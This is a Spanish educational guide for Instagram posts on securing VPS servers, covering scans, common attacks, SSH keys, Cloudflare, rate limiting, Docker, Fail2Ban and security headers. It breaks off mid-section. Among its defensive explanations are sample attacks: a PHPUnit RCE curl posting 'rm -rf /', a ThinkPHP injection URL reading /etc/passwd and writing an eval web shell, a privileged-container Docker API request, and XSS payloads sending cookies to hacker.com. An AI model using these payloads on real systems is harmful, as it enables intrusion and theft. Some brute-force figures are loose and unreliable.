# 🎬 Contenido Educativo: Seguridad en Servidores VPS
## Para Instagram Tech - Fuente de Conocimiento

> **⚠️ DISCLAIMER DE SEGURIDAD AL FINAL DEL DOCUMENTO**
> Antes de publicar CUALQUIER contenido, lee la sección "QUÉ NO COMPARTIR NUNCA"

---

## 📚 Índice de Temas para Contenido

1. [Por qué los 404 son tus amigos](#1-por-qué-los-404-son-tus-amigos)
2. [Anatomía de un escaneo automatizado](#2-anatomía-de-un-escaneo-automatizado)
3. [Los ataques más comunes a servidores](#3-los-ataques-más-comunes-a-servidores)
4. [Seguridad en capas (Defense in Depth)](#4-seguridad-en-capas-defense-in-depth)
5. [SSH: Por qué las contraseñas son peligrosas](#5-ssh-por-qué-las-contraseñas-son-peligrosas)
6. [Cloudflare: Tu escudo contra DDoS](#6-cloudflare-tu-escudo-contra-ddos)
7. [Rate Limiting: Control de tráfico](#7-rate-limiting-control-de-tráfico)
8. [Docker: Aislamiento de aplicaciones](#8-docker-aislamiento-de-aplicaciones)
9. [Fail2Ban: Defensa automática](#9-fail2ban-defensa-automática)
10. [Headers de Seguridad HTTP](#10-headers-de-seguridad-http)

---

## 1. Por qué los 404 son tus amigos

### 🎯 Concepto para Instagram

**Título:** "404 Not Found: El error que te salva de hackers"

**Idea principal:**
Cuando ves un 404 en tus logs del servidor, ¡celebra! Significa que el atacante buscó algo que NO tienes, y por lo tanto, no pudo explotarlo.

### 📖 Conocimiento Base

**El mito:**
- 404 = Error malo
- 404 = Mi sitio está roto
- 404 = Experiencia de usuario negativa

**La realidad en servidores:**
- 404 en logs de seguridad = **Ataque FALLIDO**
- 404 en rutas de exploits = **Sistema PROTEGIDO**
- 404 es mejor que 200 OK en rutas maliciosas

**Ejemplos visualizables:**

```
❌ PELIGROSO (200 OK):
GET /vendor/phpunit/.../eval-stdin.php HTTP/1.1" 200 OK
→ ¡Encontraron una vulnerabilidad!

✅ SEGURO (404 Not Found):
GET /vendor/phpunit/.../eval-stdin.php HTTP/1.1" 404 Not Found
→ No tienes ese archivo, ataque fallido
```

**Analogía para explicar:**
```
Ladrón probando puertas en un edificio:
🚪❌ Puerta cerrada = 404 Not Found
🚪✅ Puerta abierta = 200 OK
🔓💰 Puerta abierta con joyas = 200 OK + datos sensibles
```

### 🎨 Ideas de Reel/Post

1. **Carrusel:** "5 códigos HTTP que debes conocer como DevOps"
   - 200: Todo bien (o todo mal si es un exploit)
   - 404: No encontrado (tu mejor amigo en seguridad)
   - 403: Acceso denegado (firewall funcionando)
   - 429: Demasiadas peticiones (rate limiting activo)
   - 500: Error del servidor (revisa tus logs)

2. **Video corto:** Mostrar logs reales (sanitizados) con 404s y explicar "Estos son 15 intentos de hackeo... que fallaron"

3. **Post educativo:** "¿Por qué mi servidor recibe peticiones a archivos que no existen?"
   - Respuesta: Bots escanean millones de IPs buscando vulnerabilidades conocidas

---

## 2. Anatomía de un escaneo automatizado

### 🎯 Concepto para Instagram

**Título:** "Tu servidor recibe 1000+ intentos de hackeo al día (y ni lo sabías)"

**Idea principal:**
Los bots maliciosos escanean TODO internet 24/7 buscando servidores vulnerables. No es personal, es automatizado.

### 📖 Conocimiento Base

**Cómo funcionan los escaneos masivos:**

1. **Generación de objetivos:**
   ```
   Script automatizado genera lista de IPs:
   31.97.138.1
   31.97.138.2
   31.97.138.3
   ...
   31.97.138.255
   ```

2. **Escaneo de puertos:**
   ```
   nmap -sV 31.97.138.0/24
   
   Busca puertos abiertos:
   - 22 (SSH)
   - 80 (HTTP)
   - 443 (HTTPS)
   - 3306 (MySQL)
   - 5432 (PostgreSQL)
   - 6379 (Redis)
   ```

3. **Fingerprinting (identificación):**
   ```
   GET / HTTP/1.1
   
   Headers de respuesta revelan:
   - Server: nginx/1.18.0
   - X-Powered-By: PHP/7.4.3
   
   → Ahora saben qué exploits probar
   ```

4. **Ataque con exploits conocidos:**
   ```
   Prueban 100+ vulnerabilidades conocidas:
   - PHPUnit RCE
   - WordPress exploits
   - ThinkPHP injection
   - Cisco VPN vulnerabilities
   - Laravel Debug mode
   - etc.
   ```

**Estadísticas impactantes:**
- Un servidor promedio recibe **50-100 intentos de escaneo por día**
- **Millones de IPs** son escaneadas diariamente
- **Bots automatizados** operan 24/7 sin descanso
- **Tiempo desde deployment hasta primer ataque: ~2 horas**

### 🎨 Ideas de Reel/Post

1. **Video:** "Puse un servidor en internet y esto pasó en las primeras 24 horas"
   - Mostrar gráfico de intentos de ataque
   - Explicar que es NORMAL

2. **Carrusel:** "Cómo los hackers encuentran tu servidor"
   - Slide 1: Escaneo masivo de IPs
   - Slide 2: Detección de puertos abiertos
   - Slide 3: Identificación de software
   - Slide 4: Ataque con exploits conocidos
   - Slide 5: Cómo protegerte

3. **Infografía:** "Qué información revela tu servidor al mundo"
   - IP pública
   - Puertos abiertos
   - Versión de software
   - Certificados SSL
   - DNS records

---

## 3. Los ataques más comunes a servidores

### 🎯 Concepto para Instagram

**Título:** "Top 5 ataques que TODO servidor recibe (y cómo evitarlos)"

### 📖 Conocimiento Base

#### 3.1 **Ataque: Robo de archivos de configuración**

**Qué buscan:**
```
/.env
/.env.bak
/.git/config
/config.php
/wp-config.php
```

**Por qué es peligroso:**
```bash
# Contenido típico de .env
DATABASE_URL=postgresql://admin:password123@localhost/mydb
OPENAI_API_KEY=sk-proj-AbC123...
JWT_SECRET=supersecret
```

**Cómo evitarlo:**
- ✅ **NUNCA** servir archivos ocultos (`.env`, `.git`)
- ✅ Configurar Nginx para bloquear `location ~ /\.`
- ✅ `.env` fuera del document root
- ✅ Usar variables de entorno en producción

**Señal de que estás protegido:**
```
GET /.env HTTP/1.1" 404 Not Found ✅
```

---

#### 3.2 **Ataque: PHPUnit RCE (Remote Code Execution)**

**Qué buscan:**
```
/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php
```

**Qué hace la vulnerabilidad:**
```bash
# Atacante envía código PHP malicioso
curl http://tu-servidor.com/path/to/eval-stdin.php \
  -d '<?php system("rm -rf /"); ?>'

# El servidor lo EJECUTA → Desastre total
```

**Por qué es tan peligroso:**
- Ejecución de código arbitrario
- Acceso root potencial
- Robo de base de datos
- Instalación de backdoors

**Cómo evitarlo:**
- ✅ Mantener PHPUnit actualizado
- ✅ NO exponer `/vendor/` en producción
- ✅ Usar `.htaccess` o Nginx para bloquear
- ✅ Mejor aún: no tener PHP si no lo usas

**Señal de que estás protegido:**
```
GET /vendor/phpunit/.../eval-stdin.php HTTP/1.1" 404 Not Found ✅
```

---

#### 3.3 **Ataque: Fuerza bruta SSH**

**Qué hacen:**
```bash
Prueban combinaciones comunes:
- root:root
- root:password
- root:123456
- admin:admin
- user:user
```

**Estadísticas alarmantes:**
- **3,824 intentos en un mes** (caso real)
- Bots prueban **1000+ contraseñas por día**
- **Diccionarios con millones de contraseñas**

**Por qué las contraseñas NO son suficientes:**
```
Tiempo para romper contraseñas:
- "password123"     → 0.00001 segundos
- "P@ssw0rd!"       → 2 minutos
- "Tr0ub4dor&3"     → 3 días
- SSH Key (2048bit) → 6.4 cuatrillones de años
```

**Cómo evitarlo:**
- ✅ **SSH Keys obligatorias** (desactivar contraseñas)
- ✅ Cambiar puerto 22 a otro no estándar
- ✅ Restringir acceso solo a tu IP
- ✅ Fail2Ban para banear atacantes

**Señal de que estás protegido:**
```bash
# Logs muestran intentos fallidos
Failed password for root from 178.62.198.209 port 52156 ssh2

# Pero NINGUNO exitoso (porque usas SSH keys)
```

---

#### 3.4 **Ataque: ThinkPHP Code Injection**

**Qué buscan:**
```
/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=cat%20/etc/passwd
```

**Qué hace la vulnerabilidad:**
```php
// Permite ejecutar CUALQUIER función PHP
call_user_func_array('system', ['cat /etc/passwd'])

// Ejemplos de abuso:
call_user_func_array('system', ['rm -rf /'])
call_user_func_array('file_put_contents', ['/tmp/shell.php', '<?php eval($_POST["cmd"]); ?>'])
```

**Por qué es tan común:**
- ThinkPHP muy popular en China
- Bots buscan esta vulnerabilidad en TODAS las IPs
- Fácil de explotar si el servidor es vulnerable

**Cómo evitarlo:**
- ✅ Mantener ThinkPHP actualizado (si lo usas)
- ✅ WAF (Web Application Firewall)
- ✅ Validar y sanitizar TODOS los inputs
- ✅ No usar ThinkPHP si no es necesario

**Señal de que estás protegido:**
```
GET /index.php?s=/index/\think\app/invokefunction... HTTP/1.1" 404 Not Found ✅
```

---

#### 3.5 **Ataque: Docker API Exposure**

**Qué buscan:**
```
GET /containers/json HTTP/1.1
```

**Qué hace la vulnerabilidad:**
```bash
# Si Docker API está expuesta sin autenticación:
curl http://tu-servidor.com/containers/json
→ Lista TODOS tus contenedores

# Atacante puede:
curl -X POST http://tu-servidor.com/containers/create \
  -d '{"Image":"alpine", "Cmd":["sh"], "HostConfig":{"Privileged":true}}'

→ Crear contenedor PRIVILEGIADO
→ Escapar a host
→ Acceso ROOT completo al servidor
```

**Por qué es tan peligroso:**
- Docker API tiene acceso root
- Contenedores privilegiados pueden acceder al host
- Ejecución de código arbitrario

**Cómo evitarlo:**
- ✅ Docker API solo en socket Unix (`/var/run/docker.sock`)
- ✅ NUNCA exponer en puerto TCP sin TLS + autenticación
- ✅ Nginx/Apache NO debe hacer proxy a Docker API
- ✅ Usar Docker Swarm o Kubernetes con RBAC

**Señal de que estás protegido:**
```
GET /containers/json HTTP/1.1" 404 Not Found ✅
```

---

### 🎨 Ideas de Reel/Post

1. **Serie de 5 posts:** Cada ataque en un post separado con:
   - Qué buscan
   - Cómo funciona
   - Cómo protegerte

2. **Video comparativo:** "Servidor SIN seguridad vs servidor PROTEGIDO"
   - Lado izquierdo: 200 OK en todos los exploits → ☠️
   - Lado derecho: 404 Not Found → ✅

3. **Infografía:** "Top 5 archivos que los hackers buscan en tu servidor"

---

## 4. Seguridad en capas (Defense in Depth)

### 🎯 Concepto para Instagram

**Título:** "Por qué 1 capa de seguridad NO es suficiente"

**Idea principal:**
La seguridad efectiva usa múltiples capas. Si una falla, las demás te protegen.

### 📖 Conocimiento Base

**Analogía del castillo medieval:**
```
Castillo fortificado:
1. Foso con agua (Cloudflare - Bloquea DDoS)
2. Muralla exterior (Firewall UFW - Filtra puertos)
3. Puerta principal (Nginx - Reverse proxy + rate limiting)
4. Guardias (Fail2Ban - Bannea IPs maliciosas)
5. Puertas interiores (Autenticación OAuth)
6. Salas separadas (Docker containers - Aislamiento)
7. Bóveda (Cifrado de datos sensibles)
```

**Capas de seguridad en servidores web:**

#### Capa 1: **CDN/DDoS Protection (Cloudflare)**
```
Función: Absorber ataques masivos
Bloquea: 
- DDoS (millones de peticiones simultáneas)
- Bots maliciosos conocidos
- Ataques de inyección SQL
Limitaciones: No protege SSH ni puertos no-HTTP
```

#### Capa 2: **Firewall de red (UFW/iptables)**
```
Función: Filtrar puertos y protocolos
Permite SOLO:
- Puerto 80 (HTTP) desde Cloudflare
- Puerto 443 (HTTPS) desde Cloudflare
- Puerto 22 (SSH) desde TU IP únicamente
Bloquea TODO lo demás
```

#### Capa 3: **Reverse Proxy (Nginx/Apache)**
```
Función: Proxy, rate limiting, headers de seguridad
- Rate limiting: Max 10 req/s por IP
- Headers de seguridad: X-Frame-Options, CSP, etc.
- Ocultar información del servidor backend
- Bloquear rutas sospechosas (/.env, /.git)
```

#### Capa 4: **IDS/IPS (Fail2Ban)**
```
Función: Detección y respuesta automática
Monitorea logs en tiempo real:
- Muchos 404 → IP baneada por 24h
- Intentos SSH fallidos → IP baneada permanentemente
- Escaneos de vulnerabilidades → IP baneada
```

#### Capa 5: **Autenticación (OAuth, JWT, SSH Keys)**
```
Función: Verificar identidad
- OAuth con Google/GitHub
- JWT tokens con expiración
- SSH keys en lugar de contraseñas
- MFA (Multi-Factor Authentication)
```

#### Capa 6: **Aislamiento (Docker/VMs)**
```
Función: Contener brechas de seguridad
Si hackean el contenedor de FastAPI:
- NO pueden acceder a PostgreSQL
- NO pueden acceder al host
- NO pueden leer otros contenedores
```

#### Capa 7: **Cifrado**
```
Función: Proteger datos en tránsito y reposo
- HTTPS/TLS (datos en tránsito)
- Cifrado de base de datos (datos en reposo)
- Secrets en variables de entorno (nunca en código)
```

**Por qué funciona:**
```
Atacante debe:
1. Pasar Cloudflare ❌
2. Pasar Firewall ❌
3. Pasar Nginx ❌
4. Pasar Fail2Ban ❌
5. Romper autenticación ❌
6. Escapar del contenedor ❌
7. Descifrar datos ❌

Probabilidad de éxito: ~0.00001%
```

### 🎨 Ideas de Reel/Post

1. **Carrusel:** "Las 7 capas de seguridad que uso en mis servidores"

2. **Video animado:** Mostrar cómo un ataque intenta pasar cada capa y falla

3. **Infografía:** "Por qué 1 firewall NO es suficiente"

---

## 5. SSH: Por qué las contraseñas son peligrosas

### 🎯 Concepto para Instagram

**Título:** "Tu contraseña SSH 'segura' puede romperse en 3 días"

### 📖 Conocimiento Base

**Matemáticas de fuerza bruta:**

```
Contraseña: "P@ssw0rd123"
- 12 caracteres
- Mayúsculas, minúsculas, números, símbolos
- Espacio de búsqueda: 72^12 ≈ 7.2 × 10^22 combinaciones

Velocidad de ataque:
- 1 intento por segundo (SSH throttling) = 2.3 × 10^15 años
- 1000 intentos por segundo (botnet) = 2.3 × 10^12 años
- 1,000,000 intentos/s (GPU cluster) = 2.3 × 10^9 años

Pero...
```

**La trampa: Diccionarios y contraseñas comunes**

```
Top 10 contraseñas más usadas:
1. 123456
2. password
3. 123456789
4. 12345678
5. 12345
6. 1234567
7. password123
8. 12345678
9. password1
10. 123123

Bots prueban PRIMERO estas variaciones:
- password → Password → p@ssword → P@ssw0rd
- admin123 → Admin123 → @dmin123
```

**SSH Keys: Seguridad matemática**

```
SSH Key RSA 2048 bits:
- 2^2048 combinaciones posibles
- ≈ 6.4 × 10^616 combinaciones

Velocidad de ataque:
- Con supercomputadora más rápida del mundo
- Probando 1 trillón de keys por segundo
- Tiempo para romperla: 6.4 × 10^596 años

Edad del universo: 13.8 × 10^9 años

→ IMPOSIBLE romper por fuerza bruta
```

**Ventajas adicionales de SSH Keys:**

1. **No se pueden capturar por keylogger**
   - Contraseña: puede ser robada si alguien ve tu pantalla
   - SSH Key: está en un archivo, nunca la escribes

2. **No se pueden adivinar**
   - Contraseña: "passwordjuanito" → predecible
   - SSH Key: completamente aleatoria

3. **Pueden ser protegidas con passphrase**
   - Doble factor de seguridad
   - Incluso si roban tu key, necesitan la passphrase

4. **Revocables sin cambiar todo**
   - Contraseña comprometida: cambiarla en TODOS los servicios
   - SSH Key comprometida: eliminar solo esa key

### 🎨 Ideas de Reel/Post

1. **Video:** "Cuánto tarda un hacker en adivinar tu contraseña" (con animación de tiempo)

2. **Comparación visual:**
   ```
   Contraseña fuerte: 🔒 (3 días para romper)
   vs
   SSH Key: 🔒🔒🔒🔒🔒🔒🔒 (6.4×10^596 años)
   ```

3. **Tutorial:** "Cómo configurar SSH Keys en 5 minutos"

---

## 6. Cloudflare: Tu escudo contra DDoS

### 🎯 Concepto para Instagram

**Título:** "Cómo Cloudflare detuvo un ataque de 71 millones de peticiones/segundo"

### 📖 Conocimiento Base

**¿Qué es un ataque DDoS?**

```
DDoS = Distributed Denial of Service

Ataque normal:
1 atacante → Tu servidor (8 GB RAM)
1000 peticiones/seg → Servidor aguanta

Ataque DDoS:
1,000,000 atacantes (botnet) → Tu servidor
1,000,000,000 peticiones/seg → Servidor cae en 2 segundos
```

**Cómo funciona Cloudflare:**

```
SIN Cloudflare:
Atacante → Tu VPS (8 GB RAM, 4 CPU)
            ↓
         💥 CRASH

CON Cloudflare:
1,000,000 atacantes → Cloudflare (275+ datacenters, capacidad infinita)
                                    ↓
                            Filtra tráfico malicioso
                                    ↓
                            Solo tráfico legítimo → Tu VPS
                                                      ↓
                                                   ✅ FUNCIONA
```

**Capacidades de Cloudflare:**

```
Record de ataque mitigado: 71 millones req/s
Tráfico diario procesado: 46+ millones req/s
Red global: 275+ ciudades en 100+ países
Capacidad total: 154+ Tbps
```

**Funciones de protección:**

1. **DDoS Protection**
   - Detecta patrones de ataque
   - Distribuye carga entre datacenters
   - Challenge pages para verificar humanos

2. **Bot Management**
   - Identifica bots maliciosos
   - Permite bots buenos (Google, Bing)
   - Challenge/block automático

3. **WAF (Web Application Firewall)**
   - Bloquea inyección SQL
   - Bloquea XSS (Cross-Site Scripting)
   - Bloquea path traversal

4. **Rate Limiting**
   - Límites por IP
   - Límites por país
   - Límites por endpoint

5. **Caching**
   - Reduce carga en servidor origen
   - Respuestas más rápidas
   - Menos tráfico a tu VPS

**Estadísticas impactantes:**

```
Costos de ataque DDoS:
- Pequeño (1 Gbps): $10-50/hora
- Mediano (10 Gbps): $100-200/hora  
- Grande (100 Gbps): $1000+/hora

Costo de Cloudflare Free:
- $0/mes
- Protección contra ataques ilimitados
```

### 🎨 Ideas de Reel/Post

1. **Video:** "Qué pasa cuando recibo un ataque DDoS con vs sin Cloudflare"

2. **Infografía:** "Cloudflare vs ataque DDoS: Los números"

3. **Post educativo:** "Por qué tu servidor de $10/mes necesita Cloudflare"

---

## 7. Rate Limiting: Control de tráfico

### 🎯 Concepto para Instagram

**Título:** "Cómo limitar que un usuario haga 1000 peticiones por segundo"

### 📖 Conocimiento Base

**¿Qué es Rate Limiting?**

```
Sin Rate Limiting:
Usuario hace 10,000 peticiones/segundo
→ Servidor intenta procesarlas todas
→ CPU 100%, RAM 100%
→ Otros usuarios no pueden acceder
→ Servidor cae

Con Rate Limiting:
Usuario hace 10,000 peticiones/segundo
→ Servidor procesa 10 peticiones/segundo
→ Las demás reciben 429 Too Many Requests
→ CPU 20%, RAM 30%
→ Otros usuarios acceden normalmente
→ Servidor funciona perfecto
```

**Algoritmos de Rate Limiting:**

#### 1. **Token Bucket**
```
Ejemplo: 10 peticiones por segundo

Bucket con 10 tokens
Cada petición consume 1 token
Se regeneran tokens a razón de 10/segundo

Usuario hace 15 peticiones rápidas:
- Peticiones 1-10: ✅ OK (tokens disponibles)
- Peticiones 11-15: ❌ 429 Too Many Requests
- Después de 1 segundo: Tiene 10 tokens nuevos
```

#### 2. **Leaky Bucket**
```
Ejemplo: Procesar 10 peticiones/segundo

Cola con capacidad de 100 peticiones
Peticiones salen a razón fija de 10/segundo

Usuario envía 50 peticiones:
- Se agregan a la cola
- Se procesan de a 10 por segundo
- Toma 5 segundos procesarlas todas
```

#### 3. **Fixed Window**
```
Ejemplo: 100 peticiones por minuto

Ventana de tiempo: 10:00:00 - 10:00:59
Usuario puede hacer 100 peticiones en esa ventana
A las 10:01:00 se resetea el contador
```

**Configuración típica:**

```nginx
# Nginx rate limiting
limit_req_zone $binary_remote_addr zone=api_limit:10m rate=10r/s;

location /api/ {
    limit_req zone=api_limit burst=20 nodelay;
}
```

**Traducción:**
- `rate=10r/s`: 10 peticiones por segundo por IP
- `burst=20`: Permite ráfagas de hasta 20 peticiones
- `nodelay`: No hacer esperar, devolver 429 inmediatamente

**Casos de uso:**

1. **API pública:**
   - 100 req/min para usuarios no autenticados
   - 1000 req/min para usuarios autenticados
   - 10,000 req/min para clientes enterprise

2. **Login endpoint:**
   - 5 intentos por minuto
   - Previene fuerza bruta de contraseñas

3. **Upload de archivos:**
   - 10 archivos por hora
   - Previene abuso de almacenamiento

4. **Scraping:**
   - 1 petición cada 2 segundos
   - Permite crawlers legítimos, bloquea bots agresivos

### 🎨 Ideas de Reel/Post

1. **Animación:** Mostrar token bucket llenándose y vaciándose

2. **Comparación:** "Tu API sin rate limiting vs con rate limiting"

3. **Tutorial:** "Cómo agregar rate limiting en Nginx en 5 minutos"

---

## 8. Docker: Aislamiento de aplicaciones

### 🎯 Concepto para Instagram

**Título:** "Por qué Docker es más seguro que instalar todo en el servidor"

### 📖 Conocimiento Base

**Problema sin Docker:**

```
Servidor tradicional (todo instalado en host):
/
├── /var/www/app1/ (Node.js)
├── /var/www/app2/ (Python)
├── /var/www/app3/ (PHP)
├── /etc/mysql/
├── /etc/redis/
└── ...

Si hackean app3 (PHP):
→ Tienen acceso a TODO el sistema de archivos
→ Pueden leer /etc/mysql/ (credenciales)
→ Pueden modificar app1 y app2
→ Pueden instalar backdoors persistentes
```

**Con Docker:**

```
Servidor con Docker:
/
├── Container 1: app1 (Node.js)
│   └── Solo ve sus propios archivos
├── Container 2: app2 (Python)
│   └── Solo ve sus propios archivos
├── Container 3: app3 (PHP)
│   └── Solo ve sus propios archivos
├── Container 4: MySQL
│   └── Solo accesible por apps autorizadas
└── Container 5: Redis
    └── Solo accesible por apps autorizadas

Si hackean Container 3 (PHP):
→ Solo tienen acceso a archivos de ese contenedor
→ NO pueden leer MySQL
→ NO pueden modificar otros contenedores
→ Eliminas el contenedor y despliegas uno nuevo
```

**Características de seguridad:**

#### 1. **Namespaces (Aislamiento)**
```
Cada contenedor tiene su propio:
- PID namespace (no ve procesos del host)
- NET namespace (red aislada)
- MNT namespace (sistema de archivos aislado)
- USER namespace (usuarios aislados)
```

#### 2. **Cgroups (Límites de recursos)**
```
docker run --memory="512m" --cpus="1.0" myapp

→ Contenedor limitado a:
   - 512 MB RAM
   - 1 CPU core

Si intenta usar más:
→ Docker lo mata automáticamente
→ No puede tumbar el servidor completo
```

#### 3. **Redes aisladas**
```
docker network create backend_net

docker run --network=backend_net postgres
docker run --network=backend_net fastapi

Resultado:
- FastAPI puede hablar con PostgreSQL
- Internet NO puede acceder directamente a PostgreSQL
```

#### 4. **Imágenes inmutables**
```
Cada vez que despliegas:
→ Usas la misma imagen probada
→ No hay "config drift"
→ Si hay backdoor, lo detectas con image scanning
```

**Ejemplo de ataque contenido:**

```
Escenario: Atacante explota vulnerabilidad en FastAPI

Sin Docker:
1. RCE en FastAPI ☠️
2. Lee /etc/passwd
3. Lee /etc/postgresql/
4. Roba toda la base de datos
5. Instala backdoor en /root/.bashrc
6. Persiste después de reboot

Con Docker:
1. RCE en FastAPI ☠️
2. Lee /app/ (solo archivos del contenedor)
3. NO puede acceder a PostgreSQL (red aislada)
4. NO puede modificar el host
5. Eliminas contenedor: docker rm -f fastapi_container
6. Despliegas nuevo: docker run myapp:latest
7. Ataque eliminado ✅
```

### 🎨 Ideas de Reel/Post

1. **Animación:** Mostrar contenedores como cajas aisladas

2. **Comparación:** "Hackeo en servidor tradicional vs servidor Docker"

3. **Tutorial:** "Por qué deberías Dockerizar tu aplicación"

---

## 9. Fail2Ban: Defensa automática

### 🎯 Concepto para Instagram

**Título:** "Cómo mi servidor se defiende solo de ataques"

### 📖 Conocimiento Base

**¿Qué es Fail2Ban?**

```
Sistema de prevención de intrusiones (IPS)

Monitorea logs en tiempo real:
/var/log/nginx/access.log
/var/log/auth.log
/var/log/mysql/error.log

Detecta patrones maliciosos:
- Muchos 404 en poco tiempo
- Intentos SSH fallidos
- Escaneos de vulnerabilidades

Acción automática:
→ Agrega regla al firewall
→ Bloquea IP por 24 horas (configurable)
```

**Ejemplo real:**

```
Logs de Nginx:
178.62.198.209 - - [10:00:01] "GET /.env HTTP/1.1" 404
178.62.198.209 - - [10:00:02] "GET /.git/config HTTP/1.1" 404
178.62.198.209 - - [10:00:03] "GET /config.php HTTP/1.1" 404
178.62.198.209 - - [10:00:04] "GET /wp-config.php HTTP/1.1" 404
178.62.198.209 - - [10:00:05] "GET /.env.bak HTTP/1.1" 404
178.62.198.209 - - [10:00:06] "GET /admin/.env HTTP/1.1" 404

Fail2Ban detecta:
→ 6 peticiones a rutas sospechosas en 6 segundos
→ Umbral: 5 peticiones en 10 minutos
→ ACCIÓN: Banear 178.62.198.209 por 24 horas

Firewall:
sudo iptables -A INPUT -s 178.62.198.209 -j DROP

Resultado:
✅ IP baneada
✅ No puede seguir escaneando
✅ No consume recursos del servidor
```

**Filtros comunes:**

#### 1. **SSH Brute Force**
```bash
# /etc/fail2ban/jail.local
[sshd]
enabled = true
port = 22
maxretry = 3
findtime = 600
bantime = 86400

# 3 intentos fallidos en 10 minutos → Ban 24 horas
```

#### 2. **Nginx 404 Scanning**
```bash
[nginx-noscript]
enabled = true
port = http,https
maxretry = 6
findtime = 60
bantime = 3600

# 6 peticiones a scripts no existentes en 1 minuto → Ban 1 hora
```

#### 3. **WordPress Brute Force**
```bash
[wordpress]
enabled = true
port = http,https
maxretry = 5
findtime = 300
bantime = 86400

# 5 intentos de login fallidos en 5 minutos → Ban 24 horas
```

**Estadísticas de efectividad:**

```
Antes de Fail2Ban:
- 3,824 intentos SSH por mes
- 1,000+ escaneos de vulnerabilidades por día
- Logs de 5 GB por mes

Después de Fail2Ban:
- 200 intentos SSH por mes (↓ 95%)
- 100 escaneos por día (↓ 90%)
- Logs de 500 MB por mes (↓ 90%)

Bots aprenden que tu servidor "pelea de vuelta"
→ Prefieren objetivos más fáciles
```

**Comandos útiles:**

```bash
# Ver IPs baneadas
sudo fail2ban-client status sshd

# Desbanear IP manualmente
sudo fail2ban-client set sshd unbanip 1.2.3.4

# Ver logs de acciones
sudo tail -f /var/log/fail2ban.log
```

### 🎨 Ideas de Reel/Post

1. **Video:** "Mi servidor baneando atacantes en tiempo real"

2. **Antes/Después:** "Logs de ataques antes vs después de Fail2Ban"

3. **Tutorial:** "Configura Fail2Ban en 10 minutos"

---

## 10. Headers de Seguridad HTTP

### 🎯 Concepto para Instagram

**Título:** "5 headers HTTP que protegen tu sitio de hackers"

### 📖 Conocimiento Base

**¿Qué son los headers de seguridad?**

```
Headers HTTP normales:
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 1234

Headers de SEGURIDAD:
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
X-XSS-Protection: 1; mode=block
Content-Security-Policy: default-src 'self'
Strict-Transport-Security: max-age=31536000
```

**Headers importantes explicados:**

#### 1. **X-Frame-Options: DENY**

**Qué previene:** Clickjacking

**Ataque sin header:**
```html
<!-- Sitio malicioso: hacker.com -->
<iframe src="https://tu-banco.com/transferir">
  <!-- Iframe invisible encima de un botón "Click aquí para ganar $1000" -->
</iframe>

Usuario cree que hace click en "ganar dinero"
En realidad hace click en "transferir $1000" de su banco
```

**Con header:**
```
X-Frame-Options: DENY
→ Navegador rechaza cargar tu sitio en iframe
→ Ataque imposible
```

**Valor recomendado:**
```
X-Frame-Options: DENY  (nunca permitir iframes)
o
X-Frame-Options: SAMEORIGIN  (solo iframes del mismo dominio)
```

---

#### 2. **X-Content-Type-Options: nosniff**

**Qué previene:** MIME type sniffing

**Ataque sin header:**
```
Atacante sube archivo: imagen.jpg
Contenido real: Código JavaScript malicioso

Navegador "inteligente":
→ Detecta que NO es imagen
→ Lo ejecuta como JavaScript
→ Código malicioso se ejecuta
```

**Con header:**
```
X-Content-Type-Options: nosniff
→ Navegador respeta Content-Type declarado
→ Si dice image/jpeg, SOLO lo trata como imagen
→ No ejecuta código malicioso
```

---

#### 3. **X-XSS-Protection: 1; mode=block**

**Qué previene:** Cross-Site Scripting (XSS)

**Ataque XSS:**
```html
<!-- Comentario en un foro sin sanitización -->
Nombre: <script>fetch('https://hacker.com/steal?cookie='+document.cookie)</script>

Cuando alguien ve el comentario:
→ Script se ejecuta
→ Roba cookies de sesión
→ Atacante puede hacerse pasar por la víctima
```

**Con header:**
```
X-XSS-Protection: 1; mode=block
→ Navegador detecta intento de XSS
→ Bloquea ejecución de la página
```

**Nota:** Este header está deprecado en favor de Content-Security-Policy, pero aún útil para navegadores antiguos.

---

#### 4. **Content-Security-Policy (CSP)**

**Qué previene:** Múltiples ataques (XSS, data injection, etc.)

**CSP básico:**
```
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.example.com
```

**Traducción:**
```
default-src 'self'
→ Por defecto, solo cargar recursos del mismo dominio

script-src 'self' https://cdn.example.com
→ Scripts solo desde mi dominio o cdn.example.com
→ Bloquea <script src="https://hacker.com/malware.js">
```

**Ejemplo de ataque bloqueado:**
```html
<!-- Atacante inyecta en campo de formulario -->
<img src="x" onerror="fetch('https://hacker.com/steal?data='+document.body.innerHTML)">

Con CSP:
→ Navegador bloquea la petición a hacker.com
→ Ataque fallido
```

**CSP avanzado:**
```
Content-Security-Policy: 
  default-src 'self';
  script-src 'self' 'nonce-xyz123';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: https:;
  font-src 'self';
  connect-src 'self' https://api.example.com;
  frame-ancestors 'none';
```

---

#### 5. **Strict-Transport-Security (HSTS)**

**Qué previene:** SSL Stripping (downgrade a HTTP)

**Ataque sin HSTS:**
```
Usuario escribe: banco.com (sin https://)
↓
Navegador intenta: http://banco.com
↓
Atacante en red pública (WiFi) intercepta
↓
Atacante hace proxy: http://banco.com → https://banco.com
↓
Usuario ve http:// (sin candado)
Atacante puede leer todo el tráfico
```

**Con HSTS:**
```
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload

Primera visita (HTTPS):
→ Navegador guarda header HSTS

Siguientes visitas (incluso si usuario escribe http://):
→ Navegador AUTOMÁTICAMENTE usa https://
→ Ataque imposible
```

**Preload HSTS:**
```
Agregarse a lista de preload de navegadores:
→ Navegadores incluyen tu dominio en lista hardcodeada
→ SIEMPRE usan HTTPS desde la PRIMERA visita
→ Máxima protección
```

---

#### 6. **Referrer-Policy**

**Qué previene:** Fuga de información en URLs

**Problema:**
```
Usuario en: https://tu-app.com/dashboard?token=abc123&email=user@example.com
Hace click en: https://sitio-externo.com

Sin Referrer-Policy:
→ sitio-externo.com recibe:
   Referer: https://tu-app.com/dashboard?token=abc123&email=user@example.com
→ Filtraron token y email
```

**Con header:**
```
Referrer-Policy: strict-origin-when-cross-origin

→ sitio-externo.com recibe solo:
   Referer: https://tu-app.com
   (Sin query params ni path)
```

---

#### 7. **Permissions-Policy (antes Feature-Policy)**

**Qué previene:** Abuso de APIs del navegador

**Sin header:**
```
Sitio malicioso embebido:
<iframe src="https://hacker.com">
